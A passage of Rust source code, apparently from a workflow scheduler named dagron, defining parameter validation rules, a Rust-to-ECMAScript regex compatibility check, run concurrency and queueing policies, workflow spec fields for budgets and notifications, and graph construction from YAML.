    /// parameter was before this field), `int` or `bool`. A parameter is
    /// still text where it is substituted; this says which text is allowed.
    #[serde(default, rename = "type", skip_serializing_if = "Option::is_none")]
    pub kind: Option<ParamType>,
    /// For `type: int`: the smallest value allowed.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub min: Option<i64>,
    /// For `type: int`: the largest value allowed.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub max: Option<i64>,
}

/// What a parameter's value is read as ([`ParamRule::kind`]).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum ParamType {
    String,
    /// A whole number, in `i64`, written in decimal (`-3`, `40`) with no `+`
    /// and no leading zeros (`05` and `+5` are refused, `0` is not).
    Int,
    /// `true` or `false`, and nothing else.
    Bool,
}

impl ParamRule {
    /// Whether `value` satisfies `enum` and `pattern`. `enforce_required` adds the
    /// non-empty check. `Err` is the reason, phrased to follow the parameter name.
    pub(crate) fn check(
        &self,
        value: &str,
        enforce_required: bool,
    ) -> std::result::Result<(), String> {
        if value.is_empty() {
            return if self.required && enforce_required {
                Err("is required".to_string())
            } else {
                Ok(())
            };
        }
        match self.kind {
            Some(ParamType::Int) => {
                let n: i64 = value
                    .parse()
                    .map_err(|_| "must be a whole number".to_string())?;
                // Decimal as written once: no `+`, no leading zeros, no
                // `-0`. What a task is given is then the one text of the
                // number, so `05` and `5` are never two values (two lock
                // keys, two cache keys) of one.
                if n.to_string() != value {
                    return Err(format!("must be written as {n}"));
                }
                if let Some(min) = self.min.filter(|min| n < *min) {
                    return Err(format!("must be at least {min}"));
                }
                if let Some(max) = self.max.filter(|max| n > *max) {
                    return Err(format!("must be at most {max}"));
                }
            }
            Some(ParamType::Bool) if value != "true" && value != "false" => {
                return Err("must be true or false".to_string());
            }
            _ => {}
        }
        if !self.choices.is_empty() && !self.choices.iter().any(|c| c == value) {
            return Err(format!("must be one of: {}", self.choices.join(", ")));
        }
        if let Some(p) = &self.pattern {
            let re = compile_param_pattern(p).map_err(|e| e.to_string())?;
            if !re.is_match(value) {
                return Err(format!("must match {p}"));
            }
        }
        Ok(())
    }

    /// The rule as a JSON Schema for one property, for a client that builds a
    /// form or a tool's input from it (an MCP tool's `inputSchema`). An
    /// `int` is an `integer` there, a `bool` a `boolean`; the client sends the
    /// value as text, which [`Self::check`] then reads.
    pub fn json_schema(&self) -> serde_json::Value {
        let mut s = serde_json::Map::new();
        let kind = match self.kind {
            Some(ParamType::Int) => "integer",
            Some(ParamType::Bool) => "boolean",
            Some(ParamType::String) | None => "string",
        };
        s.insert("type".into(), kind.into());
        if !self.choices.is_empty() {
            let values = self
                .choices
                .iter()
                .map(|c| match self.kind {
                    Some(ParamType::Int) => c
                        .parse::<i64>()
                        .map_or_else(|_| c.as_str().into(), Into::into),
                    _ => c.as_str().into(),
                })
                .collect();
            s.insert("enum".into(), serde_json::Value::Array(values));
        }
        if let Some(p) = &self.pattern {
            // JSON Schema's pattern is a search; ours matches the whole value.
            // And it is an ECMAScript regex, ours a Rust one: a pattern that
            // ECMAScript would not read, or would read otherwise, is left out
            // (dagron still checks it), and kept as written under
            // `x-dagron-pattern` for a client that reads Rust's syntax.
            if ecmascript_pattern(p) {
                s.insert("pattern".into(), format!("^(?:{p})$").into());
            } else {
                s.insert("x-dagron-pattern".into(), p.as_str().into());
            }
        }
        if let Some(min) = self.min {
            s.insert("minimum".into(), min.into());
        }
        if let Some(max) = self.max {
            s.insert("maximum".into(), max.into());
        }
        if let Some(d) = &self.description {
            s.insert("description".into(), d.as_str().into());
        }
        serde_json::Value::Object(s)
    }

    /// The rule's own consistency, apart from any value: what [`DagSpec::check_params`]
    /// refuses as an authoring error. `Err` follows `param_schema.<name>`.
    pub(crate) fn validate(&self) -> std::result::Result<(), String> {
        if self.choices.is_empty()
            && self.pattern.is_none()
            && !self.required
            && self.description.is_none()
            && self.kind.is_none()
            && self.min.is_none()
            && self.max.is_none()
        {
            return Err(" sets no rule (use required, enum, pattern or type)".to_string());
        }
        let mut seen = std::collections::HashSet::new();
        if let Some(dup) = self.choices.iter().find(|c| !seen.insert(c.as_str())) {
            return Err(format!(".enum lists '{dup}' twice"));
        }
        if self.choices.iter().any(String::is_empty) {
            return Err(".enum has an empty entry; use required for that".to_string());
        }
        if let Some(p) = &self.pattern {
            compile_param_pattern(p).map_err(|e| format!(".pattern is not a valid regex: {e}"))?;
        }
        let int = self.kind == Some(ParamType::Int);
        if !int && (self.min.is_some() || self.max.is_some()) {
            return Err(" sets min/max, which only a `type: int` has".to_string());
        }
        if let (Some(min), Some(max)) = (self.min, self.max) {
            if min > max {
                return Err(format!(" has min {min} above max {max}"));
            }
        }
        match self.kind {
            Some(ParamType::Int) | Some(ParamType::Bool) if self.pattern.is_some() => {
                return Err(" sets a pattern, which only a string has".to_string());
            }
            Some(ParamType::Bool) if !self.choices.is_empty() => {
                return Err(" sets enum on a bool, which is true or false already".to_string());
            }
            Some(ParamType::Int) => {
                for c in &self.choices {
                    let Ok(n) = c.parse::<i64>() else {
                        return Err(format!(".enum lists '{c}', which is not a whole number"));
                    };
                    // As a value given is read ([`Self::check`]): a choice
                    // written `05` could never be chosen, as `05` is refused
                    // as not canonical and `5` is not the choice.
                    if n.to_string() != *c {
                        return Err(format!(".enum lists '{c}', which is written {n}"));
                    }
                }
            }
            _ => {}
        }
        Ok(())
    }
}

fn compile_param_pattern(p: &str) -> std::result::Result<regex::Regex, regex::Error> {
    regex::Regex::new(&format!(r"\A(?:{p})\z"))
}

/// Whether `p`, a Rust regex, is written in what ECMAScript reads the same
/// way (with or without its `u` flag), so a JSON Schema `pattern` can carry
/// it. Conservative: only literals, `.`, bracketed classes of literals and
/// ranges, alternation, plain and non-capturing groups, the repetitions both
/// have, `^`/`$`, and `\d`, `\w`, `\s`. Anything else (inline flags, named
/// groups, `\A`, `\z`, `\b`, `\p{…}`, `[[:alpha:]]`, class set operations,
/// escapes ECMAScript does not have) is not.
///
/// Where both read it, a value ECMAScript matches is one dagron's check
/// matches, but for a few characters no form should hold: `.`, which
/// ECMAScript does not let match `\r`, U+2028 or U+2029 either; `\d` and
/// `\w`, which are Unicode in Rust and ASCII in ECMAScript; and `\s`, which
/// in ECMAScript also matches U+FEFF. The schema is a client's guide; the
/// server's check is the rule.
pub(crate) fn ecmascript_pattern(p: &str) -> bool {
    use regex_syntax::ast::{
        AssertionKind, Ast, ClassSet, ClassSetItem, GroupKind, HexLiteralKind, Literal,
        LiteralKind, SpecialLiteralKind,
    };
    // What ECMAScript lets be escaped with a `u` flag (its syntax
    // characters and `/`); in a class, `-` too.
    fn literal(l: &Literal, in_class: bool) -> bool {
        match &l.kind {
            LiteralKind::Verbatim => {
                if in_class {
                    // `]` first in a Rust class is a literal, and closes an
                    // empty class in ECMAScript.
                    !matches!(l.c, ']' | '[' | '\\')
                } else {
                    !matches!(l.c, ']' | '{' | '}')
                }
            }
            // `\/` is a superfluous escape in Rust, and one ECMAScript has.
            LiteralKind::Meta | LiteralKind::Superfluous => {
                "^$\\.*+?()[]{}|/".contains(l.c) || (in_class && l.c == '-')
            }
            LiteralKind::HexFixed(HexLiteralKind::X | HexLiteralKind::UnicodeShort) => true,
            LiteralKind::Special(
                SpecialLiteralKind::Tab
                | SpecialLiteralKind::LineFeed
                | SpecialLiteralKind::CarriageReturn
                | SpecialLiteralKind::VerticalTab
                | SpecialLiteralKind::FormFeed,
            ) => true,
            _ => false,
        }
    }
    fn perl(c: &regex_syntax::ast::ClassPerl) -> bool {
        // Negated, ECMAScript's ASCII `\D` and `\W` match more than Rust's.
        !c.negated
    }
    fn class_item(item: &ClassSetItem) -> bool {
        match item {
            ClassSetItem::Empty(_) => true,
            ClassSetItem::Literal(l) => literal(l, true),
            ClassSetItem::Range(r) => literal(&r.start, true) && literal(&r.end, true),
            ClassSetItem::Perl(c) => perl(c),
            ClassSetItem::Union(u) => u.items.iter().all(class_item),
            _ => false,
        }
    }
    fn walk(ast: &Ast, p: &str) -> bool {
        match ast {
            Ast::Empty(_) | Ast::Dot(_) => true,
            Ast::Literal(l) => literal(l, false),
            Ast::Assertion(a) => {
                matches!(a.kind, AssertionKind::StartLine | AssertionKind::EndLine)
            }
            Ast::ClassPerl(c) => perl(c),
            Ast::ClassBracketed(c) => match &c.kind {
                ClassSet::Item(item) => class_item(item),
                ClassSet::BinaryOp(_) => false,
            },
            Ast::Repetition(r) => {
                // `{,n}` and `{ 1, 3 }` are Rust's, not ECMAScript's.
                let op = &p[r.op.span.start.offset..r.op.span.end.offset];
                // Lazy (`*?`, `{1,3}?`), as ECMAScript writes it too.
                let op = if r.greedy {
                    op
                } else {
                    op.strip_suffix('?').unwrap_or(op)
                };
                let counted = op
                    .strip_prefix('{')
                    .and_then(|o| o.strip_suffix('}'))
                    .is_some_and(|o| {
                        let (lo, hi) = o.split_once(',').unwrap_or((o, ""));
                        !lo.is_empty()
                            && lo.bytes().all(|b| b.is_ascii_digit())
                            && hi.bytes().all(|b| b.is_ascii_digit())
                    });
                (matches!(op, "*" | "+" | "?") || counted) && walk(&r.ast, p)
            }
            Ast::Group(g) => {
                let plain = match &g.kind {
                    GroupKind::CaptureIndex(_) => true,
                    GroupKind::NonCapturing(flags) => flags.items.is_empty(),
                    GroupKind::CaptureName { .. } => false,
                };
                plain && walk(&g.ast, p)
            }
            Ast::Alternation(a) => a.asts.iter().all(|a| walk(a, p)),
            Ast::Concat(c) => c.asts.iter().all(|a| walk(a, p)),
            Ast::Flags(_) | Ast::ClassUnicode(_) => false,
        }
    }
    regex_syntax::ast::parse::Parser::new()
        .parse(p)
        .is_ok_and(|ast| walk(&ast, p))
}

/// What becomes of a run that arrives while its workflow has
/// [`DagSpec::max_active_runs`] runs in flight (`when_full`), counted under
/// its [`DagSpec::concurrency_key`] where it has one.
///
/// - `refuse`: it is not made, and its caller is told
///   ([`crate::models::MaxActiveRunsReached`]). What a workflow that states
///   nothing gets.
/// - `queue`: it is made, and waits. Its tasks are held until a run before it
///   has ended, and the runs that wait are let in oldest first.
/// - `supersede`: it is made, and every run of its key that is before it is
///   cancelled, the ones that wait as the ones that run. It waits for what
///   they had running to stop, and is then let in. Needs
///   `max_active_runs: 1`.
///
/// A run that waits is a run: it reads `running`, with `queued_at` and no
/// `admitted_at`, and it is cancelled as any other.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum WhenFull {
    #[default]
    Refuse,
    Queue,
    Supersede,
}

impl WhenFull {
    /// As a workflow writes it.
    pub fn as_str(self) -> &'static str {
        match self {
            WhenFull::Refuse => "refuse",
            WhenFull::Queue => "queue",
            WhenFull::Supersede => "supersede",
        }
    }

    /// Whether a run over the cap is made and waits.
    pub fn waits(self) -> bool {
        !matches!(self, WhenFull::Refuse)
    }
}

/// How many runs may wait for one workflow, or for one concurrency key of
/// it: `DAGRON_MAX_WAITING_RUNS` (default 100, floor 1). A run past it is
/// refused as one is by `when_full: refuse`, so a schedule that fires faster
/// than its runs end fills a queue this long and no longer.
///
/// Read once and kept: a run's admission reads it every time.
pub fn max_waiting_runs() -> i64 {
    static MAX: std::sync::OnceLock<i64> = std::sync::OnceLock::new();
    *MAX.get_or_init(|| {
        std::env::var("DAGRON_MAX_WAITING_RUNS")
            .ok()
            .and_then(|v| v.trim().parse::<i64>().ok())
            .unwrap_or(100)
            .max(1)
    })
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct DagSpec {
    pub name: String,
    /// Top-level workflow parameters (defaults). Referenced as `{{ name }}` in any
    /// task field and overridable when this workflow is itself called as a template.
    #[serde(default)]
    pub parameters: BTreeMap<String, String>,
    /// Constraints on the top-level `parameters`, enforced when a run is
    /// triggered (`DagGraph::from_yaml_with_params`): `required`, `enum`,
    /// `pattern`. Keyed by parameter name; every key must also be declared under
    /// `parameters:` so a typo cannot silently leave a parameter unconstrained.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub param_schema: BTreeMap<String, ParamRule>,
    /// Scopes [`Self::max_active_runs`] to runs sharing this value instead of to
    /// the whole workflow: `max_active_runs: 1` with
    /// `concurrency_key: "{{ stack }}"` allows one run per stack, in parallel
    /// across stacks. Accepts `{{ param }}` templates; requires
    /// `max_active_runs`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub concurrency_key: Option<String>,
    /// Reusable sub-DAGs callable via a task's `template:` field. Expanded inline
    /// into the main `tasks` graph at run-creation time (see [`crate::expand`]).
    #[serde(default)]
    pub templates: Vec<TemplateSpec>,
    /// Template libraries to import (`use: [library, library/template]`).
    ///
    /// Resolved by `dagron-api` before this parser runs, which appends the
    /// libraries' templates to [`Self::templates`] and removes the key. Declared
    /// here, rather than left unknown, because `DagSpec` carries no
    /// `deny_unknown_fields`: a path that never resolved it (a file ingest, a git
    /// sync) would otherwise drop it and fail later as an unrelated "unknown
    /// template". `expand` refuses it with the actual cause.
    #[serde(default, rename = "use", skip_serializing_if = "Vec::is_empty")]
    pub uses: Vec<String>,
    /// Labels for organizing and filtering workflows (parity fast-win #26 —
    /// Airflow #16432 colored tags / #24464 folder view, Dagster #14530). Purely
    /// organizational — the engine ignores them; the workflow registry surfaces
    /// them on `GET /api/workflows` and filters with `?tag=`. Each tag is
    /// `[A-Za-z0-9_.-]`, ≤64 chars.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub tags: Vec<String>,
    /// The team a run of this workflow is counted against where the
    /// installation caps each team's runs in flight
    /// (`MAX_INFLIGHT_RUNS_PER_TEAM`, SCALE_ROADMAP 1.5): a label for fairness
    /// between teams that share one installation, not a permission, as any
    /// workflow may name any team. A tag's charset and length; `{{ param }}`
    /// templates are filled as the run is made. Unset is [`DEFAULT_TEAM`].
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub team: Option<String>,
    /// Run-level wall-clock budget in seconds. When the run has been `running` longer than
    /// this, the engine's deadline sweep marks it `failed` and cancels its
    /// remaining tasks. `None` = no run-level deadline (per-task `timeout_secs`
    /// still applies). Must be ≥ 1 when set.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub run_timeout_secs: Option<u64>,
    /// Maximum number of **concurrently active runs** of this workflow (matched
    /// by name). When this many runs of the workflow are already `running`,
    /// `create_run` refuses to start another with a `MaxActiveRunsReached` error
    /// (parity fast-win #21 — Argo #12757 workflow concurrency control / Prefect
    /// deployment concurrency limits): the API returns 429, a queue source
    /// requeues the submission, and schedule/backfill fires are held back
    /// (backfill retries when a slot frees). `None`/`0` = unlimited. Enforced at
    /// run creation only — it caps concurrent runs, not per-task concurrency.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub max_active_runs: Option<u32>,
    /// What becomes of a run that arrives at that cap: refused (the default),
    /// made to wait its turn, or made and the runs before it cancelled
    /// ([`WhenFull`]). Requires `max_active_runs`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub when_full: Option<WhenFull>,
    /// Per-run resource budget. A run that would exceed it is refused at
    /// creation with a [`crate::models::TaskBudgetExceeded`] error, before
    /// anything executes.
    ///
    /// This exists because a scheduler called by an agent is an unbounded
    /// amplifier: one tool call can fan out to hundreds of tasks, and the first
    /// place anyone notices is the invoice. `budget:` is the author's ceiling on
    /// how big one run of this workflow is allowed to get.
    ///
    /// Distinct from [`Self::max_active_runs`], which caps how many runs of a
    /// workflow are in flight; this caps how big *one* of them may be. Also
    /// distinct from `DAGRON_MAX_TASKS_PER_RUN`, which is the operator's
    /// process-wide ceiling against an OOM: that one protects the engine from
    /// every workflow, this one lets a workflow's author say what *this* one is
    /// supposed to cost.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub budget: Option<RunBudget>,
    /// Soft SLA deadline. Unlike `run_timeout_secs`
    /// (which cancels), exceeding this only **emits an alert** — a
    /// `run.deadline_exceeded` outbox event + a metric — and leaves the run
    /// running. `None` = no deadline alert.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub deadline: Option<DeadlineSpec>,
    /// Post-run notifications. Today: a `git` commit-status target so a run's
    /// result shows up as a check on the commit that triggered it (forge
    /// feedback). String fields accept `{{ param }}` templates, resolved against
    /// `parameters` when the notification fires.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub notify: Option<NotifySpec>,
    /// Name of the task whose output becomes the *run's* result.
    /// When set, a succeeding run copies that task's output
    /// into `workflow_runs.output`, so a caller waiting on the run
    /// (`POST /runs?wait=true` / `GET /runs/{id}/wait`) gets a single return value
    /// — dagron as a durable function. The named task must exist and not be a
    /// hook. `None` = the run has no distinguished result.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub result_from: Option<String>,
    /// Workflow-level default **runner class** applied to every task that does
    /// not set its own [`TaskSpec::runner_class`] — so an ETL workflow routes
    /// wholesale to the ETL runner pool with one line. `None` = `"default"`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub runner_class: Option<String>,
    /// Named **environment** (variable set + secrets, managed via the UI/API)
    /// this workflow runs against. Its variables become `{{ env.NAME }}`
    /// template references (merged under the workflow's own `parameters` at run
    /// creation), and its secrets are resolvable via
    /// `value_from: {secret: NAME}` at dispatch — so one spec runs against
    /// staging or prod by changing a single line.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub environment: Option<String>,
    /// Workflow-wide task defaults (the DRY block): every field set here is
    /// applied to each task that doesn't override it, so retries/timeouts/
    /// images/env don't have to be repeated on every task. See [`TaskDefaults`]
    /// for the exact merge rules.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub task_defaults: Option<TaskDefaults>,
    /// **Dataset triggers** (Airflow dataset scheduling / Dagster asset
    /// sensors): fire a run of this *registered* workflow when one of these
    /// datasets records a new update (a task with a matching `produces:`
    /// succeeded, or — where the feature is on — an external event was
    /// posted). Subscribe to one dataset, or to several and compose them with
    /// [`DagSpec::datasets_mode`]. Fires coalesce: updates that arrive while a
    /// fire is being processed produce one run, not one per event. Empty = not
    /// dataset-triggered.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub on_datasets: Vec<String>,
    /// How multiple [`DagSpec::on_datasets`] entries combine:
    /// `"any"` — fire when any subscribed dataset updates (default); `"all"` —
    /// fire only once *every* subscribed dataset has updated since the last
    /// fire (the Airflow AND-of-datasets semantics, e.g. "refresh the join
    /// once both upstream tables landed"). Meaningless with a single dataset.
    ///
    /// `all` is the only construct with correct fan-in semantics. The
    /// alternative — trigger on one upstream and `wait: { dataset: … }` on the
    /// other — stamps the sensor's cursor when the task *parks*, so an upstream
    /// that refreshed before this run started does not satisfy it and the run
    /// hangs to its `run_timeout_secs` waiting for that dataset's next update.
    /// Reach for `all` whenever the arrival order of the upstreams is not
    /// guaranteed.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub datasets_mode: Option<String>,
    pub tasks: Vec<TaskSpec>,
}

/// `task_defaults:` — declared once, merged into every task (including tasks
/// inside `templates`). Merge rules, per field:
///
/// * Optional task fields (`timeout_secs`, `docker_image`, `runner_class`,
///   `retry_max_delay_secs`): the default applies only when the task leaves
///   the field unset.
/// * `max_attempts` / `retry_delay_secs`: the default applies when the task
///   uses the field's built-in default (1 / 0) — i.e. a task wins by writing
///   any explicit non-default value.
/// * `env`: default vars are **prepended**; a task var with the same name
///   shadows the default (last write wins at the executor).
#[derive(Debug, Clone, Default, Deserialize, Serialize)]
pub struct TaskDefaults {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub max_attempts: Option<u32>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub retry_delay_secs: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub retry_max_delay_secs: Option<u64>,
    /// DAG-wide default for [`TaskSpec::retry_on_timeout`]; applies to any task
    /// that does not set its own.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub retry_on_timeout: Option<bool>,
    /// DAG-wide [`TaskSpec::retry_budgets`]. Applies **per class**, not
    /// wholesale: a task that names `nan-loss` keeps its own number and still
    /// inherits the default's `gpu-ecc`. Written the other way — all-or-nothing
    /// — a task overriding one class would silently lose every other budget the
    /// workflow declared, which is precisely the failure this feature exists to
    /// stop.
    #[serde(default, skip_serializing_if = "std::collections::BTreeMap::is_empty")]
    pub retry_budgets: std::collections::BTreeMap<String, u32>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub timeout_secs: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub docker_image: Option<String>,
    /// DAG-wide [`TaskSpec::image_pull_policy`] for tasks that set none.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub image_pull_policy: Option<ImagePullPolicy>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub runner_class: Option<String>,
    /// DAG-wide dispatch priority default; applies to any task that leaves its
    /// own [`TaskSpec::priority`] at the built-in `0`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub priority: Option<i64>,
    /// DAG-wide default concurrency [`TaskSpec::pool`] for tasks that set none.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pool: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub env: Vec<EnvVar>,
}

/// Post-run notification targets (`notify:` block).
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct NotifySpec {
    /// Post a commit status / PR check to a Git forge on run finalization.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub git: Option<GitNotify>,
    /// POST a JSON event to an arbitrary HTTP endpoint on run finalization
    /// and/or soft-deadline breach.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub webhook: Option<WebhookNotify>,
    /// Post a message to a Slack incoming webhook.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub slack: Option<SlackNotify>,
}

/// A `notify.webhook` target. The engine POSTs
/// `{ "event", "run_id", "workflow", "status", "at" }` as JSON. `url` is
/// `{{ param }}`-templated like the git target's fields.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct WebhookNotify {
    pub url: String,
    /// Events that fire it: any of `succeeded`, `failed`, `cancelled`,
    /// `deadline_exceeded`. Empty (the default) = all of them.
    #[serde(default)]
    pub on: Vec<String>,
}

/// A `notify.slack` incoming-webhook target (the channel is fixed by the
/// webhook itself). `webhook_url` is `{{ param }}`-templated.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct SlackNotify {
    pub webhook_url: String,
    /// Events that fire it. Empty (the default) = `failed` +
    /// `deadline_exceeded` only — chat channels want incidents, not every green
    /// run; list events explicitly (e.g. `[succeeded, failed]`) to widen it.
    #[serde(default)]
    pub on: Vec<String>,
}

/// A `notify.git` commit-status target. String fields are `{{ param }}`-templated.
///
/// Besides the workflow's own parameters, four `run.*` names resolve in these
/// fields, because the things an author most wants in a check are things only
/// the engine knows: `{{ run.id }}`, `{{ run.workflow }}`, `{{ run.status }}`
/// and `{{ run.images }}` (the distinct task images, first-appearance order).
/// The dot keeps them clear of ordinary parameter names; where one collides,
/// the engine's value wins, so a check cannot be made to report whatever a
/// caller put in a parameter.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct GitNotify {
    /// `github` or `gitlab`.
    pub provider: String,
    /// GitHub `owner/repo`, or GitLab project path/id.
    pub repo: String,
    /// Commit SHA the status attaches to — usually `"{{ commit_sha }}"` from a
    /// parameter the CI caller supplies.
    pub sha: String,
    /// Status context/name shown on the commit (default `dagron`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub context: Option<String>,
    /// Optional link back to the run.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub target_url: Option<String>,
    /// The one line of text the check shows. Absent (the default) keeps the
    /// engine's own "dagron run succeeded" wording.
    ///
    /// Worth setting when the run *produced* something the reviewer is looking
    /// for. A workflow whose image is built from a recipe is the case this was
    /// added for: `description: "built {{ run.images }}"` turns the check on
    /// the pull request that changed the recipe into the answer to what came
    /// out of it, instead of a pass/fail that says nothing about which image.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
}

/// The team of a run whose workflow names none ([`DagSpec::team`]).
pub const DEFAULT_TEAM: &str = "default";

impl DagSpec {
    /// The team a run of this spec is counted against: the one it names, or
    /// [`DEFAULT_TEAM`].
    pub fn team(&self) -> &str {
        self.team.as_deref().unwrap_or(DEFAULT_TEAM)
    }

    /// Check `param_schema` against the current `parameters`. A malformed rule is
    /// an ordinary error; a value that breaks a rule is a typed
    /// [`crate::models::ParameterInvalid`]. `enforce_required` is true only when
    /// a run is being triggered.
    pub fn check_params(&self, enforce_required: bool) -> Result<()> {
        for (name, rule) in &self.param_schema {
            if !self.parameters.contains_key(name) {
                bail!(
                    "param_schema.{name} has no matching entry under parameters: \
                     (declare it, with \"\" as the default if there is none)"
                );
            }
            rule.validate()
                .map_err(|e| anyhow::anyhow!("param_schema.{name}{e}"))?;
            let value = self.parameters.get(name).map(String::as_str).unwrap_or("");
            rule.check(value, enforce_required).map_err(|reason| {
                anyhow::Error::new(crate::models::ParameterInvalid { name: name.clone(), reason })
            })?;
        }
        Ok(())
    }
}

#[derive(Clone)]
pub struct DagGraph {
    pub spec: DagSpec,
    /// The parameter values this graph was expanded with: the spec's declared
    /// defaults, with any overrides merged over them. Expansion consumes them
    /// (`spec.parameters` is empty afterwards), so they are kept here for the
    /// run row, which stores them for templates resolved after submit:
    /// `notify.git`'s `sha: "{{ commit_sha }}"` is read when the run ends.
    /// Empty for a graph built by [`Self::from_spec`].
    pub parameters: BTreeMap<String, String>,
    /// The caps on each team's runs in flight the run is made within
    /// (`MAX_INFLIGHT_RUNS_PER_TEAM`, SCALE_ROADMAP 1.5), where the door that
    /// admits it gave them ([`Self::within_team_caps`]). Asked in the
    /// transaction that writes the run, of the team it is written with, as
    /// `max_active_runs` is: concurrent submits of one team cannot then each
    /// count a place free and all take it. `None` for no team's cap.
    team_caps: Option<std::sync::Arc<crate::inflight::TeamCaps>>,
    /// Built as a run compiled from an action workflow
    /// ([`Self::from_compiled_yaml_with_params`]): the one graph that may
    /// bear a name [`crate::action::refuse_reserved_name`] refuses.
    compiled_action: bool,
    graph: DiGraph<String, ()>,
    node_index: HashMap<String, petgraph::graph::NodeIndex>,
}

impl DagGraph {
    /// Parse a workflow YAML, expand any `template:` calls into a flat leaf-only
    /// DAG (sub-workflows: recursion, fan-out, parameters), then build
    /// and validate the graph. This is the single entry point every submit path
    /// uses, so sub-workflow support is uniform across the API, cron, and ingest.
    pub fn from_yaml(yaml: &str) -> Result<Self> {
        Self::from_yaml_within(yaml, None)
    }

    /// [`from_yaml`](Self::from_yaml), its expansion stopped with
    /// [`crate::expand::PastTheRoom`] as soon as its task rows pass `room`,
    /// where one is given: the room `MAX_INFLIGHT_TASKS` leaves
    /// ([`crate::inflight::Room::rows`]).
    pub fn from_yaml_within(yaml: &str, room: Option<usize>) -> Result<Self> {
        // A UTF-8 byte-order mark (a Windows editor's) is not part of the first key.
        let yaml = yaml.strip_prefix('\u{FEFF}').unwrap_or(yaml);
        crate::action::refuse_as_run(yaml)?;
        let spec: DagSpec = serde_yaml::from_str(yaml)?;
        crate::action::refuse_reserved_name(&spec.name)?;
        Self::authored_within(spec, room)
    }

    /// [`from_yaml`](Self::from_yaml) for a workflow compiled from an action
    /// workflow, as its check builds one (no run, so `required` parameters
    /// may be missing): the authoring kin of
    /// [`from_compiled_yaml_with_params`](Self::from_compiled_yaml_with_params),
    /// and like it the only way to a graph of a compiled run's name. It takes
    /// a [`crate::action::CompiledRun`], which only the compiler makes: no
    /// YAML a caller sends reaches it.
    pub fn from_compiled_yaml(run: &crate::action::CompiledRun) -> Result<Self> {
        let spec = Self::compiled_spec(run)?;
        Ok(Self {
            compiled_action: true,
            ..Self::authored_within(spec, None)?
        })
    }

    fn compiled_spec(run: &crate::action::CompiledRun) -> Result<DagSpec> {
        let spec: DagSpec = serde_yaml::from_str(run.yaml())?;
        // The compiler names every run it makes so; said, not assumed.
        if !crate::action::is_reserved(&spec.name) {
            bail!("workflow '{}' is not a run compiled from an action workflow", spec.name);
        }
        Ok(spec)
    }

    fn authored_within(spec: DagSpec, room: Option<usize>) -> Result<Self> {
        // Authoring path: no run is being triggered, so `required` is not
        // enforced, but a rule that is malformed or contradicts its own default
        // is still an error.
        spec.check_params(false)?;
        let parameters = spec.parameters.clone();
        let spec = crate::expand::expand_within(spec, room)?;
        Ok(Self {
            parameters,
            ..Self::from_spec(spec)?
        })
    }

    /// [`from_yaml`](Self::from_yaml) with parameter overrides merged in before
    /// expansion. This is how time-originated submits (cron, DB schedules,
    /// backfill) inject the fire's nominal time as `{{ scheduled_time }}`
    /// (RFC-3339) so tasks can reference their logical date — the
    /// data-interval idiom. Overrides win over declared defaults; keys
    /// the spec never references are harmless (unknown `{{ … }}` stays verbatim,
    /// unreferenced parameters are simply unused).
    pub fn from_yaml_with_params(
        yaml: &str,
        overrides: &BTreeMap<String, String>,
    ) -> Result<Self> {
        Self::from_yaml_with_params_within(yaml, overrides, None)
    }

    /// [`from_yaml_with_params`](Self::from_yaml_with_params) within `room`,
    /// as [`from_yaml_within`](Self::from_yaml_within) is.
    pub fn from_yaml_with_params_within(
        yaml: &str,
        overrides: &BTreeMap<String, String>,
        room: Option<usize>,
    ) -> Result<Self> {
        let yaml = yaml.strip_prefix('\u{FEFF}').unwrap_or(yaml);
        crate::action::refuse_as_run(yaml)?;
        let spec: DagSpec = serde_yaml::from_str(yaml)?;
        crate::action::refuse_reserved_name(&spec.name)?;
        Self::with_params_within(spec, overrides, room)
    }

    /// [`from_yaml_with_params`](Self::from_yaml_with_params) for a run
    /// compiled from an action workflow (`crate::action`'s `compile_plan` and
    /// `compile_apply`, written out as YAML): the one way to a graph named
    /// [`crate::action::PLAN_DAG`] or [`crate::action::APPLY_DAG`], which
